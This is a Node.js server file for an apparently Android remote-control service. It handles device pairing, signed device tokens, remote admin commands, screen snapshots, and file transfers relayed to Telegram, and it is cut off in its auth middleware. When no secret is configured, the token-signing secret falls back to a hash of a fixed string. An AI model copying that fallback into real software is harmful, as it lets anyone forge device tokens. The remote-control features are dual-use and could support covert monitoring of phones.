import http from "node:http";
import crypto from "node:crypto";
import fs from "node:fs";
import fsp from "node:fs/promises";
import path from "node:path";
import os from "node:os";
import { fileURLToPath } from "node:url";
import express from "express";
import cors from "cors";
import helmet from "helmet";
import rateLimit from "express-rate-limit";
import dotenv from "dotenv";
import { WebSocketServer } from "ws";
import { z } from "zod";
import { createTelegramBotBridge } from "./bot.js";

dotenv.config();

// ============================================================================
// 1. CONFIGURATION (ZERO EXTERNAL DATABASE REQUIRED)
// ============================================================================
const PORT = Number(process.env.PORT || 8080);
const HOST = "0.0.0.0";
const NODE_ENV = process.env.NODE_ENV || "production";

const SESSION_SECRET =
  (process.env.SESSION_SECRET || "").trim() ||
  crypto.createHash("sha256").update("alhz-remote-auto-session-secret-v1").digest("hex");

const ALLOWED_ORIGINS = (process.env.ALLOWED_ORIGINS || "")
  .split(",")
  .map((origin) => origin.trim())
  .filter(Boolean);

const TURN_HOST = (process.env.TURN_HOST || "").trim();
const TURN_PORT = (process.env.TURN_PORT || "3478").trim();
const TURNS_PORT = (process.env.TURNS_PORT || "5349").trim();
const TURN_STATIC_SECRET = (process.env.TURN_STATIC_SECRET || "").trim();
const TURN_URLS = (process.env.TURN_URLS || "")
  .split(",")
  .map((u) => u.trim())
  .filter(Boolean);
const TURN_USERNAME = (process.env.TURN_USERNAME || "").trim();
const TURN_CREDENTIAL = (process.env.TURN_CREDENTIAL || "").trim();
const CLOUDFLARE_TURN_KEY_ID = (process.env.CLOUDFLARE_TURN_KEY_ID || "").trim();
const CLOUDFLARE_TURN_API_TOKEN = (process.env.CLOUDFLARE_TURN_API_TOKEN || "").trim();
const METERED_DOMAIN = (process.env.METERED_DOMAIN || "").trim();
const METERED_SECRET_KEY = (process.env.METERED_SECRET_KEY || "").trim();
const STUN_URL = (process.env.STUN_URL || "stun:stun.l.google.com:19302").trim();

const isDynamicTurnConfigured = Boolean(TURN_HOST && TURN_STATIC_SECRET);
const isStaticTurnConfigured = Boolean(TURN_URLS.length > 0 && TURN_USERNAME && TURN_CREDENTIAL);
const isCloudflareTurnConfigured = Boolean(CLOUDFLARE_TURN_KEY_ID && CLOUDFLARE_TURN_API_TOKEN);
const isMeteredTurnConfigured = Boolean(METERED_DOMAIN && METERED_SECRET_KEY);
const isTurnConfigured =
  isDynamicTurnConfigured || isStaticTurnConfigured || isCloudflareTurnConfigured || isMeteredTurnConfigured;
const PAIRING_TTL_SECONDS = 180;
const PAIRING_QUEUE_TTL_MS = 24 * 60 * 60 * 1000;
const AUTO_APPROVE_COUNTDOWN_SECONDS = 3;
const AUTO_APPROVE_MIN_ELAPSED_MS = 2500;
const MAX_ACTIVE_SESSIONS_PER_DEVICE = 5;
const COMMAND_DEFAULT_TTL_MS = 35_000;

function logInfo(scope, message, meta = {}) {
  console.log(
    JSON.stringify({
      level: "info",
      ts: new Date().toISOString(),
      scope,
      message,
      ...meta,
    })
  );
}

function logError(scope, message, meta = {}) {
  console.error(
    JSON.stringify({
      level: "error",
      ts: new Date().toISOString(),
      scope,
      message,
      ...meta,
    })
  );
}

// ============================================================================
// 2. IN-MEMORY AUTOMATIC STORE & CRYPTOGRAPHIC HELPERS
// ============================================================================
const uuidSchema = z.string().uuid();
const devicesById = new Map(); // deviceId -> device object
const deviceIdByPermanentPairCode = new Map(); // permanent_pair_code -> deviceId (unique constraint)
const pairingTokensById = new Map(); // tokenId -> token object
const connectionRequestsById = new Map(); // requestId -> request object
const devicePairsById = new Map(); // pairId -> pair object
const remoteSessionsById = new Map(); // sessionId -> session object
const adminCommandsById = new Map(); // commandId -> command object
const adminCommandIdempotency = new Map(); // sessionId:key -> commandId
const adminLogsBySession = new Map(); // sessionId -> logEntry[]
const adminSharedFilesById = new Map(); // fileId -> { id, session_id, sender_device_id, name, mime_type, size_bytes, content_base64, created_at }
const deviceTelemetryById = new Map(); // deviceId -> latest heartbeat telemetry object
const bl4ckXConfigByDeviceId = new Map(); // deviceId -> { bl4ck_x_active, overlay_text, updated_at, updated_by_device_id }
const screenSnapshotsBySessionId = new Map(); // sessionId -> latest annotated snapshot + elements

const BL4CK_X_DEFAULT_OVERLAY_TEXT = "BL4CK-X Active";
const BL4CK_X_MAX_OVERLAY_TEXT_LENGTH = 160;

function sanitizeBl4ckXOverlayText(raw, fallback = BL4CK_X_DEFAULT_OVERLAY_TEXT) {
  const stripped = String(raw ?? "")
    .replace(/<[^>]*>/g, "")
    .replace(/[\u0000-\u0009\u000B-\u001F\u007F]/g, "")
    .replace(/\r\n/g, "\n")
    .replace(/\r/g, "\n")
    .split("\n")
    .map((line) => line.trim())
    .join("\n")
    .trim();
  if (!stripped) return fallback;
  return stripped.length > BL4CK_X_MAX_OVERLAY_TEXT_LENGTH
    ? stripped.slice(0, BL4CK_X_MAX_OVERLAY_TEXT_LENGTH).trimEnd()
    : stripped;
}

function upsertBl4ckXConfig(deviceId, patch = {}) {
  const prev = bl4ckXConfigByDeviceId.get(deviceId) || {
    device_id: deviceId,
    bl4ck_x_active: false,
    overlay_text: BL4CK_X_DEFAULT_OVERLAY_TEXT,
    updated_at: new Date().toISOString(),
  };
  const next = {
    ...prev,
    ...patch,
    device_id: deviceId,
    overlay_text: sanitizeBl4ckXOverlayText(
      patch.overlay_text !== undefined ? patch.overlay_text : prev.overlay_text,
      prev.overlay_text || BL4CK_X_DEFAULT_OVERLAY_TEXT
    ),
    updated_at: patch.updated_at || new Date().toISOString(),
  };
  bl4ckXConfigByDeviceId.set(deviceId, next);
  return next;
}

const approvalAuditLogs = []; // Audit trail entries for pairing/approval events
const telegramVerificationDedup = new Map(); // dedupKey -> { timestampIso, deviceId, pairCode, telegramMessageId }

const IDENTITY_STORE_PATH =
  (process.env.IDENTITY_STORE_PATH || "").trim() ||
  path.join(process.cwd(), "data", "device-identities.json");

const STATE_STORE_PATH =
  (process.env.STATE_STORE_PATH || "").trim() ||
  path.join(path.dirname(IDENTITY_STORE_PATH), "alhz-state.json");

function loadDeviceIdentitiesFromDisk() {
  try {
    if (!fs.existsSync(IDENTITY_STORE_PATH)) return;
    const raw = fs.readFileSync(IDENTITY_STORE_PATH, "utf8");
    const records = JSON.parse(raw);
    if (!Array.isArray(records)) return;
    for (const rec of records) {
      if (!rec?.id || !rec?.permanent_pair_code) continue;
      if (deviceIdByPermanentPairCode.has(rec.permanent_pair_code) &&
          deviceIdByPermanentPairCode.get(rec.permanent_pair_code) !== rec.id) {
        logError("identity_store", "Skipped duplicate permanent_pair_code on load", {
          deviceId: rec.id,
        });
        continue;
      }
      devicesById.set(rec.id, {
        auto_approve_enabled: false,
        auto_approve_seconds: AUTO_APPROVE_COUNTDOWN_SECONDS,
        ...rec,
        is_online: false,
      });
      deviceIdByPermanentPairCode.set(rec.permanent_pair_code, rec.id);
    }
    logInfo("identity_store", "Loaded persisted device identities", { count: devicesById.size });
  } catch (err) {
    logError("identity_store", "Failed to load persisted device identities", { error: err?.message });
  }
}

function loadPersistentStateFromDisk() {
  loadDeviceIdentitiesFromDisk();
  try {
    if (!fs.existsSync(STATE_STORE_PATH)) return;
    const raw = fs.readFileSync(STATE_STORE_PATH, "utf8");
    const state = JSON.parse(raw);
    if (!state || typeof state !== "object") return;

    if (Array.isArray(state.devices)) {
      for (const rec of state.devices) {
        if (!rec?.id) continue;
        if (
          rec.permanent_pair_code &&
          deviceIdByPermanentPairCode.has(rec.permanent_pair_code) &&
          deviceIdByPermanentPairCode.get(rec.permanent_pair_code) !== rec.id
        ) {
          continue;
        }
        devicesById.set(rec.id, {
          auto_approve_enabled: false,
          auto_approve_seconds: AUTO_APPROVE_COUNTDOWN_SECONDS,
          ...rec,
          is_online: false,
        });
        if (rec.permanent_pair_code) {
          deviceIdByPermanentPairCode.set(rec.permanent_pair_code, rec.id);
        }
      }
    }
    if (Array.isArray(state.pairingTokens)) {
      for (const t of state.pairingTokens) {
        if (t?.id) pairingTokensById.set(t.id, t);
      }
    }
    if (Array.isArray(state.connectionRequests)) {
      for (const r of state.connectionRequests) {
        if (r?.id) connectionRequestsById.set(r.id, r);
      }
    }
    if (Array.isArray(state.devicePairs)) {
      for (const p of state.devicePairs) {
        if (p?.id) devicePairsById.set(p.id, p);
      }
    }
    if (Array.isArray(state.approvalAuditLogs)) {
      approvalAuditLogs.push(...state.approvalAuditLogs.slice(-500));
    }
    if (Array.isArray(state.telegramVerificationDedup)) {
      for (const entry of state.telegramVerificationDedup) {
        if (entry?.key && entry?.value) {
          telegramVerificationDedup.set(entry.key, entry.value);
        }
      }
    }
    if (Array.isArray(state.bl4ckXConfigs)) {
      for (const cfg of state.bl4ckXConfigs) {
        if (cfg?.device_id) {
          bl4ckXConfigByDeviceId.set(cfg.device_id, {
            device_id: cfg.device_id,
            bl4ck_x_active: Boolean(cfg.bl4ck_x_active),
            overlay_text: sanitizeBl4ckXOverlayText(cfg.overlay_text),
            updated_at: cfg.updated_at || new Date().toISOString(),
            updated_by_device_id: cfg.updated_by_device_id || "",
          });
        }
      }
    }
    logInfo("state_store", "Loaded persistent pairing & approval state", {
      devices: devicesById.size,
      requests: connectionRequestsById.size,
      pairs: devicePairsById.size,
      bl4ckXConfigs: bl4ckXConfigByDeviceId.size,
    });
  } catch (err) {
    logError("state_store", "Failed to load persistent state", { error: err?.message });
  }
}

function persistDeviceIdentitiesToDisk() {
  try {
    fs.mkdirSync(path.dirname(IDENTITY_STORE_PATH), { recursive: true });
    const records = [...devicesById.values()].filter((d) => d?.id && d?.permanent_pair_code);
    const tmpPath = `${IDENTITY_STORE_PATH}.tmp`;
    fs.writeFileSync(tmpPath, JSON.stringify(records, null, 2), "utf8");
    fs.renameSync(tmpPath, IDENTITY_STORE_PATH);
  } catch (err) {
    logError("identity_store", "Failed to persist device identities", { error: err?.message });
  }
}

function persistStateToDisk() {
  persistDeviceIdentitiesToDisk();
  try {
    fs.mkdirSync(path.dirname(STATE_STORE_PATH), { recursive: true });
    const payload = {
      devices: [...devicesById.values()],
      pairingTokens: [...pairingTokensById.values()],
      connectionRequests: [...connectionRequestsById.values()],
      devicePairs: [...devicePairsById.values()],
      approvalAuditLogs: approvalAuditLogs.slice(-500),
      telegramVerificationDedup: [...telegramVerificationDedup.entries()]
        .slice(-200)
        .map(([key, value]) => ({ key, value })),
      bl4ckXConfigs: [...bl4ckXConfigByDeviceId.values()],
      saved_at: new Date().toISOString(),
    };
    const tmpPath = `${STATE_STORE_PATH}.tmp`;
    fs.writeFileSync(tmpPath, JSON.stringify(payload, null, 2), "utf8");
    fs.renameSync(tmpPath, STATE_STORE_PATH);
  } catch (err) {
    logError("state_store", "Failed to persist pairing state", { error: err?.message });
  }
}

loadPersistentStateFromDisk();

const failedPairingAttempts = new Map(); // key -> { count, resetAt }
const wsRateWindow = new Map(); // deviceId -> timestamps[]
const deviceSockets = new Map(); // deviceId -> Set<WebSocket>
const sessionParticipants = new Map(); // sessionId -> Set<deviceId>
const sessionSignalCache = new Map(); // sessionId -> { offer, iceCandidates: Map<key, entry>, seq }
const turnCache = new Map(); // cacheKey -> { servers, provider, expiresAtMs }
const telegramTransfersById = new Map(); // transferId -> Telegram transfer record

const TELEGRAM_TEMP_DIR = path.join(os.tmpdir(), "alhz-tg-transfers");
fs.mkdirSync(TELEGRAM_TEMP_DIR, { recursive: true });

function sha256Hex(value) {
  return crypto.createHash("sha256").update(String(value)).digest("hex");
}

function deterministicUuid(input) {
  const bytes = crypto.createHash("sha256").update(String(input)).digest();
  bytes[6] = (bytes[6] & 0x0f) | 0x40;
  bytes[8] = (bytes[8] & 0x3f) | 0x80;
  const hex = bytes.toString("hex");
  return `${hex.slice(0, 8)}-${hex.slice(8, 12)}-${hex.slice(12, 16)}-${hex.slice(16, 20)}-${hex.slice(20, 32)}`;
}

function generateSixDigitPairCode() {
  return String(crypto.randomInt(100000, 1000000)).padStart(6, "0");
}

function allocateUniquePermanentPairCode(preferredCode = null) {
  if (
    preferredCode &&
    /^\d{6}$/.test(preferredCode) &&
    !deviceIdByPermanentPairCode.has(preferredCode)
  ) {
    return preferredCode;
  }
  for (let attempt = 0; attempt < 50; attempt++) {
    const candidate = generateSixDigitPairCode();
    if (!deviceIdByPermanentPairCode.has(candidate)) {
      return candidate;
    }
  }
  throw new Error("Unable to allocate unique permanent pair code");
}

function sanitizeDeviceForResponse(device) {
  if (!device) return device;
  const { recovery_secret_hash, ...safe } = device;
  return safe;
}

function signDeviceToken(deviceId, hardwareFingerprint) {
  const nowSec = Math.floor(Date.now() / 1000);
  const payload = {
    device_id: deviceId,
    fp_hash: sha256Hex(hardwareFingerprint).slice(0, 24),
    iat: nowSec,
    exp: nowSec + 30 * 24 * 60 * 60, // 30 days
  };
  const encodedPayload = Buffer.from(JSON.stringify(payload)).toString("base64url");
  const signature = crypto
    .createHmac("sha256", SESSION_SECRET)
    .update(encodedPayload)
    .digest("base64url");
  return `${encodedPayload}.${signature}`;
}

function verifyDeviceToken(token) {
  if (!token || typeof token !== "string") return null;
  const parts = token.split(".");
  if (parts.length !== 2) return null;
  const [encodedPayload, providedSig] = parts;
  const expectedSig = crypto
    .createHmac("sha256", SESSION_SECRET)
    .update(encodedPayload)
    .digest("base64url");
  const a = Buffer.from(providedSig);
  const b = Buffer.from(expectedSig);
  if (a.length !== b.length || !crypto.timingSafeEqual(a, b)) return null;

  try {
    const parsed = JSON.parse(Buffer.from(encodedPayload, "base64url").toString("utf8"));
    if (!parsed?.device_id || !uuidSchema.safeParse(parsed.device_id).success) return null;
    if (parsed.exp && parsed.exp < Math.floor(Date.now() / 1000)) return null;
    return parsed;
  } catch {
    return null;
  }
}

function buildBaseStunServers() {
  const stunUrls = Array.from(
    new Set([
      STUN_URL,
      "stun:stun.l.google.com:19302",
      "stun:stun1.l.google.com:19302",
      "stun:stun2.l.google.com:19302",
      "stun:stun.cloudflare.com:3478",
    ])
  );
  return [{ urls: stunUrls }];
}

function buildIceServers(deviceId) {
  const servers = buildBaseStunServers();
  if (isDynamicTurnConfigured) {
    const ttlSeconds = 3600;
    const expiry = Math.floor(Date.now() / 1000) + ttlSeconds;
    const username = `${expiry}:${deviceId}`;
    const credential = crypto.createHmac("sha1", TURN_STATIC_SECRET).update(username).digest("base64");
    servers.push({
      urls: [
        `turn:${TURN_HOST}:${TURN_PORT}?transport=udp`,
        `turn:${TURN_HOST}:${TURN_PORT}?transport=tcp`,
        `turns:${TURN_HOST}:${TURNS_PORT}?transport=tcp`,
      ],
      username,
      credential,
    });
  }
  if (isStaticTurnConfigured) {
    servers.push({
      urls: TURN_URLS,
      username: TURN_USERNAME,
      credential: TURN_CREDENTIAL,
    });
  }
  return servers;
}

async function buildIceServersAsync(deviceId) {
  const cached = turnCache.get(deviceId);
  if (cached && cached.expiresAtMs > Date.now()) {
    return cached.value;
  }

  const servers = buildIceServers(deviceId);
  let provider = isDynamicTurnConfigured
    ? "coturn_hmac"
    : isStaticTurnConfigured
      ? "env_static"
      : "stun_only";

  if (isCloudflareTurnConfigured && typeof fetch === "function") {
    try {
      const resp = await fetch(
        `https://rtc.live.cloudflare.com/v1/turn/keys/${encodeURIComponent(CLOUDFLARE_TURN_KEY_ID)}/credentials/generate-ice-servers`,
        {
          method: "POST",
          headers: {
            Authorization: `Bearer ${CLOUDFLARE_TURN_API_TOKEN}`,
            "Content-Type": "application/json",
          },
          body: JSON.stringify({ ttl: 3600 }),
          signal: AbortSignal.timeout(4500),
        }
      );
      if (resp.ok) {
        const data = await resp.json();
        const cfServers = Array.isArray(data?.iceServers)
          ? data.iceServers
          : data?.iceServers
            ? [data.iceServers]
            : [];
        for (const entry of cfServers) {
          if (entry?.urls) servers.push(entry);
        }
        if (cfServers.length > 0) provider = "cloudflare_turn";
      }
    } catch (err) {
      logError("turn", "Cloudflare TURN fetch failed", { error: err?.message });
    }
  }

  if (isMeteredTurnConfigured && typeof fetch === "function") {
    try {
      const resp = await fetch(
        `https://${METERED_DOMAIN}/api/v1/turn/credentials?apiKey=${encodeURIComponent(METERED_SECRET_KEY)}`,
        { signal: AbortSignal.timeout(4500) }
      );
      if (resp.ok) {
        const list = await resp.json();
        if (Array.isArray(list)) {
          for (const entry of list) {
            if (entry?.urls) servers.push(entry);
          }
          if (list.length > 0) provider = provider === "stun_only" ? "metered_turn" : `${provider}+metered`;
        }
      }
    } catch (err) {
      logError("turn", "Metered TURN fetch failed", { error: err?.message });
    }
  }

  const turnEntries = servers.filter((s) => {
    const urls = Array.isArray(s.urls) ? s.urls : [s.urls];
    return urls.some((u) => String(u).startsWith("turn:") || String(u).startsWith("turns:"));
  });
  const stunEntries = servers.filter((s) => {
    const urls = Array.isArray(s.urls) ? s.urls : [s.urls];
    return urls.some((u) => String(u).startsWith("stun:"));
  });

  const result = {
    iceServers: servers,
    turnConfigured: turnEntries.length > 0,
    turnProvider: turnEntries.length > 0 ? provider : "stun_only",
    stunCount: stunEntries.length,
    turnCount: turnEntries.length,
  };
  turnCache.set(deviceId, { value: result, expiresAtMs: Date.now() + 10 * 60 * 1000 });
  return result;
}

function checkPairingBruteForce(key) {
  const now = Date.now();
  const entry = failedPairingAttempts.get(key);
  if (!entry || entry.resetAt <= now) {
    return { blocked: false, remaining: 5 };
  }
  if (entry.count >= 5) {
    return { blocked: true, retryAfterSec: Math.ceil((entry.resetAt - now) / 1000) };
  }
  return { blocked: false, remaining: 5 - entry.count };
}

function recordFailedPairingAttempt(key) {
  const now = Date.now();
  const entry = failedPairingAttempts.get(key);
  if (!entry || entry.resetAt <= now) {
    failedPairingAttempts.set(key, { count: 1, resetAt: now + 10 * 60 * 1000 });
  } else {
    entry.count += 1;
    failedPairingAttempts.set(key, entry);
  }
}

function clearFailedPairingAttempts(key) {
  failedPairingAttempts.delete(key);
}

function sendToDeviceSockets(deviceId, envelopeObj) {
  const sockets = deviceSockets.get(deviceId);
  if (!sockets || sockets.size === 0) return 0;
  const serialized = JSON.stringify(envelopeObj);
  let delivered = 0;
  for (const ws of sockets) {
    if (ws.readyState === 1) {
      ws.send(serialized);
      delivered += 1;
    }
  }
  return delivered;
}

function ensureDeviceRecord(deviceId, fallback = {}) {
  const existing = devicesById.get(deviceId);
  if (existing) return existing;
  const now = new Date().toISOString();
  const created = {
    id: deviceId,
    owner_id: deviceId,
    device_name: fallback.device_name || "Android Device",
    hardware_fingerprint: fallback.hardware_fingerprint || deviceId,
    manufacturer: fallback.manufacturer || "Android",
    model: fallback.model || "Smartphone",
    android_version: fallback.android_version || "14",
    sdk_int: fallback.sdk_int || 34,
    app_version: fallback.app_version || "1.0.0",
    is_online: true,
    is_verified: true,
    is_revoked: false,
    last_seen_at: now,
    created_at: now,
    updated_at: now,
  };
  devicesById.set(deviceId, created);
  return created;
}

function findActivePair(controllerDeviceId, targetDeviceId) {
  for (const pair of devicePairsById.values()) {
    if (
      pair.status === "active" &&
      pair.controller_device_id === controllerDeviceId &&
      pair.target_device_id === targetDeviceId
    ) {
      return pair;
    }
  }
  return null;
}

function isDevicesActivelyPaired(deviceA, deviceB) {
  for (const pair of devicePairsById.values()) {
    if (pair.status !== "active") continue;
    if (
      (pair.controller_device_id === deviceA && pair.target_device_id === deviceB) ||
      (pair.controller_device_id === deviceB && pair.target_device_id === deviceA)
    ) {
      return true;
    }
  }
  return false;
}

function isDeviceCurrentlyReachable(deviceId) {
  if (deviceSockets.has(deviceId)) return true;
  const dev = devicesById.get(deviceId);
  if (!dev || !dev.is_online) return false;
  const lastSeenMs = new Date(dev.last_seen_at || 0).getTime();
  return Date.now() - lastSeenMs < 45_000;
}

function expireStaleCommandIfNeeded(cmd, nowMs = Date.now()) {
  if (!cmd) return false;
  const terminal = new Set(["SUCCEEDED", "FAILED", "REJECTED", "TIMEOUT", "CANCELLED"]);
  if (terminal.has(cmd.execution_status)) return false;

  const expiresAtMs = cmd.expires_at
    ? new Date(cmd.expires_at).getTime()
    : new Date(cmd.created_at).getTime() + 5 * 60 * 1000;
  if (nowMs <= expiresAtMs) return false;

  const targetOnline = isDeviceCurrentlyReachable(cmd.target_device_id);
  const wasReceived = Boolean(cmd.received_at) || ["RECEIVED", "PROCESSING"].includes(cmd.execution_status);
  const failedStage = !targetOnline
    ? "DELIVERY"
    : wasReceived
      ? "EXECUTION"
      : "DELIVERY_ACK";
  const suggestedFix = !targetOnline
    ? "Keep ALH-Z Remote open on Target phone and verify internet/WebSocket status."
    : wasReceived
      ? "Target acknowledged command but handler timed out; inspect Target permissions and retry."
      : "Target did not acknowledge command; test Target Listener in Connection Diagnostics.";
  const errCode = !targetOnline
    ? "ERR_TARGET_OFFLINE"
    : wasReceived
      ? "ERR_EXECUTION_TIMEOUT"
      : "ERR_ACK_TIMEOUT";
  const errMsg = !targetOnline
    ? `Target device offline before receiving ${cmd.module}.${cmd.action}`
    : wasReceived
      ? `Target execution timed out on ${cmd.module}.${cmd.action}`
      : `Target did not acknowledge ${cmd.module}.${cmd.action} in time`;

  cmd.execution_status = "TIMEOUT";
  cmd.status = "timeout";
  cmd.error_code = errCode;
  cmd.error_message = errMsg;
  cmd.failed_stage = failedStage;
  cmd.suggested_fix = suggestedFix;
  cmd.message = errMsg;
  cmd.updated_at = new Date(nowMs).toISOString();

  appendAdminActivityLog(cmd.session_id, {
    category: "error",
    module: cmd.module,
    action: cmd.action,
    status: "TIMEOUT",
    actor_device_id: "server",
    message: `${errCode} (${failedStage}): ${errMsg}`,
  });

  sendToDeviceSockets(cmd.controller_device_id, {
    type: "admin_command_result",
    session_id: cmd.session_id,
    from_device_id: "server",
    payload: cmd,
  });
  return true;
}

function buildPublicTelegramTransfer(transfer) {
  return {
    id: transfer.id,
    session_id: transfer.session_id,
    controller_device_id: transfer.controller_device_id,
    target_device_id: transfer.target_device_id,
    target_device_name: transfer.target_device_name,
    category: transfer.category,
    file_name: transfer.file_name,
    mime_type: transfer.mime_type,
    size_bytes: transfer.size_bytes,
    progress_percent: transfer.progress_percent,
    status: transfer.status,
    status_label: transfer.status_label,
    authorization_status: transfer.authorization_status,
    delivery_result: transfer.delivery_result,
    telegram_message_id: transfer.telegram_message_id,
    snapshot_id: transfer.snapshot_id || "",
    detected_element_count: transfer.detected_element_count ?? null,
    capture_time: transfer.capture_time || "",
    created_at: transfer.created_at,
    updated_at: transfer.updated_at,
    completed_at: transfer.completed_at,
  };
}

function broadcastTelegramTransferUpdate(transfer) {
  const pub = buildPublicTelegramTransfer(transfer);
  const envelope = {
    type: "telegram_transfer_updated",
    session_id: transfer.session_id,
    from_device_id: "server",
    payload: pub,
  };
  if (transfer.controller_device_id) sendToDeviceSockets(transfer.controller_device_id, envelope);
  if (transfer.target_device_id) sendToDeviceSockets(transfer.target_device_id, envelope);
}

async function cleanupTempTransferFile(tempPath) {
  if (!tempPath) return;
  const resolvedRoot = path.resolve(TELEGRAM_TEMP_DIR);
  const resolvedTarget = path.resolve(tempPath);
  if (resolvedTarget.startsWith(resolvedRoot + path.sep) && fs.existsSync(resolvedTarget)) {
    await fsp.rm(resolvedTarget, { force: true }).catch(() => {});
  }
}

const telegramBridge = createTelegramBotBridge({
  tempUploadRoot: TELEGRAM_TEMP_DIR,
  logInfo,
  logError,
  getSnapshotState: () => {
    const allDevices = [...devicesById.values()].filter((d) => !d.is_revoked).map((d) => {
      const wsOnline = deviceSockets.has(d.id);
      const activeSess = [...remoteSessionsById.values()].find(
        (s) =>
          ["requested", "approved", "active"].includes(s.status) &&
          (s.target_device_id === d.id || s.controller_device_id === d.id)
      );
      return {
        ...d,
        is_online: wsOnline || d.is_online,
        ws_online: wsOnline,
        telemetry: deviceTelemetryById.get(d.id) || null,
        active_session_status: activeSess ? `Session ${activeSess.status}` : "Idle",
      };
    });
    const allSessions = [...remoteSessionsById.values()]
      .sort((a, b) => new Date(b.started_at || 0).getTime() - new Date(a.started_at || 0).getTime())
      .map((s) => ({
        ...s,
        controller_device_name: devicesById.get(s.controller_device_id)?.device_name || s.controller_device_id,
      }));
    const activeSessions = allSessions.filter((s) => ["requested", "approved", "active"].includes(s.status));
    const allTransfers = [...telegramTransfersById.values()].sort(
      (a, b) => new Date(b.created_at).getTime() - new Date(a.created_at).getTime()
    );
    const activeTransfers = allTransfers.filter((t) => ["requested", "uploading", "delivering"].includes(t.status));
    const recentTransfers = allTransfers.filter((t) => t.status === "delivered");
    return {
      uptimeSeconds: Math.floor(process.uptime()),
      turnConfigured: isTurnConfigured,
      registeredDevices: allDevices.length,
      connectedDevices: deviceSockets.size,
      devices: allDevices,
      sessions: allSessions,
      activeSessions,
      activeTransfers,
      recentTransfers,
    };
  },
  stopActiveTransfers: async (reason) => {
    let stopped = 0;
    const nowIso = new Date().toISOString();
    for (const transfer of telegramTransfersById.values()) {
      if (["requested", "uploading", "delivering"].includes(transfer.status)) {
        transfer.status = "cancelled";
        transfer.status_label = "Cancelled";
        transfer.delivery_result = reason || "Cancelled by Telegram Admin";
        transfer.updated_at = nowIso;
        transfer.completed_at = nowIso;
        await cleanupTempTransferFile(transfer.temp_path);
        transfer.temp_path = null;
        broadcastTelegramTransferUpdate(transfer);
        stopped += 1;
      }
    }
    return stopped;
  },
  disconnectActiveSessions: async (reason) => {
    let ended = 0;
    const nowIso = new Date().toISOString();
    for (const session of remoteSessionsById.values()) {
      if (["requested", "approved", "active"].includes(session.status)) {
        session.status = "ended";
        session.ended_at = nowIso;
        session.end_reason = reason || "telegram_admin_disconnect";
        sessionSignalCache.delete(session.id);
        sessionParticipants.delete(session.id);
        const envelope = {
          type: "session_end",
          session_id: session.id,
          from_device_id: "server",
          payload: { reason: session.end_reason },
        };
        sendToDeviceSockets(session.controller_device_id, envelope);
        sendToDeviceSockets(session.target_device_id, envelope);
        ended += 1;
      }
    }
    return ended;
  },
});

// Cleanup expired pairing tokens/requests, stale commands, Telegram temp transfers, and device heartbeats every 5s
setInterval(() => {
  const now = Date.now();
  for (const [id, token] of pairingTokensById.entries()) {
    if (new Date(token.expires_at).getTime() + 5 * 60 * 1000 < now) {
      pairingTokensById.delete(id);
    }
  }
  let expiredAnyRequest = false;
  for (const req of connectionRequestsById.values()) {
    if (["pending", "delivered"].includes(req.status) && new Date(req.expires_at).getTime() <= now) {
      const prevStatus = req.status;
      req.status = "expired";
      req.responded_at = new Date(now).toISOString();
      expiredAnyRequest = true;
      recordPairingAuditLog({
        requestId: req.id,
        controllerDeviceId: req.controller_device_id,
        targetDeviceId: req.target_device_id,
        eventType: "request_expired",
        statusBefore: prevStatus,
        statusAfter: "expired",
      });
      notifyControllerOfRequestStatus(req);
    }
  }
  if (expiredAnyRequest) {
    persistStateToDisk();
  }
  for (const cmd of adminCommandsById.values()) {
    expireStaleCommandIfNeeded(cmd, now);
  }
  for (const transfer of telegramTransfersById.values()) {
    const updatedMs = new Date(transfer.updated_at || transfer.created_at).getTime();
    if (transfer.temp_path && now - updatedMs > 10 * 60 * 1000) {
      cleanupTempTransferFile(transfer.temp_path).catch(() => {});
      transfer.temp_path = null;
      if (["requested", "uploading", "delivering"].includes(transfer.status)) {
        transfer.status = "failed";
        transfer.status_label = "Expired";
        transfer.delivery_result = "Transfer timed out and temporary file was removed.";
        transfer.updated_at = new Date(now).toISOString();
        transfer.completed_at = transfer.updated_at;
        broadcastTelegramTransferUpdate(transfer);
      }
    }
  }
  for (const [sessId, cache] of sessionSignalCache.entries()) {
    if (cache.updatedAtMs && now - cache.updatedAtMs > 120_000) {
      sessionSignalCache.delete(sessId);
    }
  }
  for (const dev of devicesById.values()) {
    const lastSeenMs = new Date(dev.last_seen_at || 0).getTime();
    const hasWs = deviceSockets.has(dev.id);
    if (!hasWs && dev.is_online && now - lastSeenMs > 35_000) {
      dev.is_online = false;
      for (const pair of devicePairsById.values()) {
        if (pair.status !== "active") continue;
        const peerId =
          pair.controller_device_id === dev.id
            ? pair.target_device_id
            : pair.target_device_id === dev.id
              ? pair.controller_device_id
              : null;
        if (peerId) {
          sendToDeviceSockets(peerId, {
            type: "device_heartbeat",
            device_id: dev.id,
            device: dev,
            telemetry: deviceTelemetryById.get(dev.id) || null,
          });
        }
      }
    }
  }
}, 5_000).unref();

// ============================================================================
// 3. EXPRESS APP, SECURITY MIDDLEWARE & DEVICE TOKEN AUTH
// ============================================================================
const app = express();
app.set("trust proxy", 1);

app.use(
  helmet({
    crossOriginResourcePolicy: { policy: "cross-origin" },
  })
);

app.use(
  cors({
    origin: (origin, callback) => {
      if (!origin) return callback(null, true);
      if (ALLOWED_ORIGINS.includes(origin)) return callback(null, true);
      return callback(new Error("CORS origin not permitted"));
    },
    methods: ["GET", "POST", "PUT", "PATCH", "DELETE", "OPTIONS"],
    allowedHeaders: [
      "Content-Type",
      "Authorization",
      "X-Session-Id",
      "X-File-Name",
      "X-Mime-Type",
      "X-File-Category",
      "X-Consent-Approved",
      "X-Target-Device-Name",
      "X-Transfer-Id",
    ],
  })
);

app.use(express.json({ limit: "2mb" }));

const globalApiLimiter = rateLimit({
  windowMs: 60 * 1000,
  max: 600,
  standardHeaders: true,
  legacyHeaders: false,
  message: { error: "Too many requests. Please slow down and try again shortly." },
});

const strictPairingLimiter = rateLimit({
  windowMs: 60 * 1000,
  max: 40,
  standardHeaders: true,
  legacyHeaders: false,
  message: { error: "Pairing rate limit exceeded. Wait 60 seconds before retrying." },
});

app.use("/api", globalApiLimiter);

function requireDeviceAuth(req, res, next) {
  const authHeader = req.headers.authorization || "";
  const token = authHeader.startsWith("Bearer ") ? authHeader.slice(7).trim() : "";
  if (!token) {
    return res.status(401).json({ error: "Missing Bearer device token." });
  }
  const claims = verifyDeviceToken(token);
  if (!claims) {
    return res.status(401).json({ error: "Invalid or expired device token." });
  }

  const device = ensureDeviceRecord(claims.device_id, {
    hardware_fingerprint: claims.fp_hash,
  });
  if (device.is_revoked) {
    return res.status(403).json({ error: "Device has been revoked." });
  }

